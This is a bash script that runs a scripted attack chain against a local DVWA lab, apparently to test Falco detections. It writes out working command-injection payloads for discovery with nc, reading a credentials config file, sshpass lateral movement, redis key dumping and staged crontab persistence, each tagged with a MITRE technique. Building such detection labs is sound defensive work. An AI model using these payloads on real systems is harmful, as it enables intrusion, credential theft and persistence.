#!/usr/bin/env bash
# S1 attack chain, driven from gd-kali over HTTP against DVWA's command injection
# (low security, /vulnerabilities/exec/). Writes runs/S1/<UTC ts>/steps.jsonl:
# one line per step {name, start, end, marker}, consumed by tests/lab/test_s1.py.
#
# Quoting note: `limactl shell` and `docker exec` here are called with bash's own
# argv (never an embedded `sh -c "<string>"`), so each attack payload is passed
# through as a single, unmangled argument all the way to curl's --data-urlencode.
# That sidesteps both re-quoting-by-hand and the Linux audit EXECVE hex-encoding
# that an extra shell layer would otherwise trigger for multi-word arguments.
set -euo pipefail

VM=gd-lab
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
OUT_DIR="$ROOT/runs/S1/$(date -u +%Y%m%dT%H%M%SZ)"
mkdir -p "$OUT_DIR"
STEPS="$OUT_DIR/steps.jsonl"
: > "$STEPS"

vm_now() { limactl shell "$VM" -- date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }
marker() { limactl shell "$VM" -- openssl rand -hex 6; }

# --- Falco cold-start gap: wait until the unit has been active >= 150s, bounded ---
# (Falco misses the first exec(s) in its first ~1-2 min; see task-4-report concerns.)
echo "[s1] waiting for Falco to warm up (>=150s active)..."
for _ in $(seq 1 24); do
  mono_us=$(limactl shell "$VM" -- systemctl show falco -p ActiveEnterTimestampMonotonic --value)
  uptime_s=$(limactl shell "$VM" -- cat /proc/uptime | awk '{print $1}')
  active_s=$(awk -v u="$uptime_s" -v m="$mono_us" 'BEGIN{printf "%.0f", u - (m/1000000)}')
  if [ "$active_s" -ge 150 ]; then echo "[s1] falco active ${active_s}s, proceeding"; break; fi
  echo "[s1] falco active ${active_s}s, waiting 10s more"
  sleep 10
done

# --- DVWA bring-up: log in, create/reset the DB if needed, set security=low ---
echo "[s1] logging into DVWA and ensuring DB + low security..."
limactl shell "$VM" -- sudo docker exec gd-kali sh -c '
set -e
C=/tmp/dvwa.cookies; rm -f $C
tok(){ grep -oP "user_token. value=.\K[a-f0-9]+"; }
T=$(curl -s -c $C http://gd-dvwa/login.php | tok)
curl -s -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -b $C -c $C http://gd-dvwa/setup.php | tok)
curl -s -b $C -c $C -d "create_db=Create+%2F+Reset+Database&user_token=$T" http://gd-dvwa/setup.php -o /dev/null
T=$(curl -s -c $C http://gd-dvwa/login.php | tok)
curl -s -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -b $C -c $C http://gd-dvwa/security.php | tok)
curl -s -b $C -c $C -d "security=low&seclev_submit=Submit&user_token=$T" http://gd-dvwa/security.php -o /dev/null
'

SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
          -o PreferredAuthentications=password -o PubkeyAuthentication=no)

inject() {
  # $1 = ip-field payload, run as: ping -c4 <this> (DVWA low security, no CSRF token
  # on this page). Passed as a single argv item straight to curl; no nested shell.
  limactl shell "$VM" -- sudo docker exec gd-kali curl -s \
    -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies \
    --data-urlencode "ip=$1" --data-urlencode "Submit=Submit" \
    http://gd-dvwa/vulnerabilities/exec/
}

run_step() {
  local name="$1" payload="$2" assert_substr="$3" mk="$4"
  local start resp end
  start=$(vm_now)
  resp=$(inject "$payload")
  end=$(vm_now)
  if [ -n "$assert_substr" ] && ! printf '%s' "$resp" | grep -qi -- "$assert_substr"; then
    echo "[s1] FAIL: step $name did not show expected output ('$assert_substr')" >&2
    exit 1
  fi
  printf '{"name":"%s","start":"%s","end":"%s","marker":"%s"}\n' "$name" "$start" "$end" "$mk" >> "$STEPS"
  echo "[s1] $name: $start -> $end (marker=$mk)"
}

echo "[s1] initial_access (T1190): command injection spawns a shell on gd-dvwa"
M=$(marker)
run_step initial_access "127.0.0.1 ; echo marker $M" "marker $M" "$M"

echo "[s1] discovery (T1046): port probes to gd-internal hosts"
run_step discovery "127.0.0.1 ; nc -z -w1 gd-redis 6379 ; nc -z -w1 gd-ssh 22 ; nc -z -w1 gd-postgres 5432" "PING 127.0.0.1" ""

echo "[s1] credential_access (T1552.001): read DVWA's config file"
M=$(marker)
run_step credential_access "127.0.0.1 ; cat /var/www/html/config/config.inc.php | tee /tmp/cred.$M" "db_password" "$M"

echo "[s1] lateral_movement (T1021.004): sshpass into gd-ssh as labuser"
run_step lateral_movement "127.0.0.1 ; sshpass -p labuser ssh ${SSH_OPTS[*]} labuser@gd-ssh whoami" "labuser" ""

echo "[s1] collection_redis (T1005): dump redis keys"
run_step collection_redis "127.0.0.1 ; redis-cli -h gd-redis PING ; redis-cli -h gd-redis KEYS '*'" "PONG" ""

echo "[s1] persistence (T1053.003): stage a crontab-style entry on gd-ssh"
# gd-ssh has no cron/crontab binary (none of our pinned images install one; see
# runbook), so the entry is written straight into a file the compromised labuser
# account can write, via the same ssh pivot as lateral_movement.
M=$(marker)
run_step persistence "127.0.0.1 ; sshpass -p labuser ssh ${SSH_OPTS[*]} labuser@gd-ssh \"printf '%s\\n' '* * * * * true' | tee -a /home/labuser/crontab.$M\"" "* * * * * true" "$M"

echo "[s1] done. steps: $STEPS"
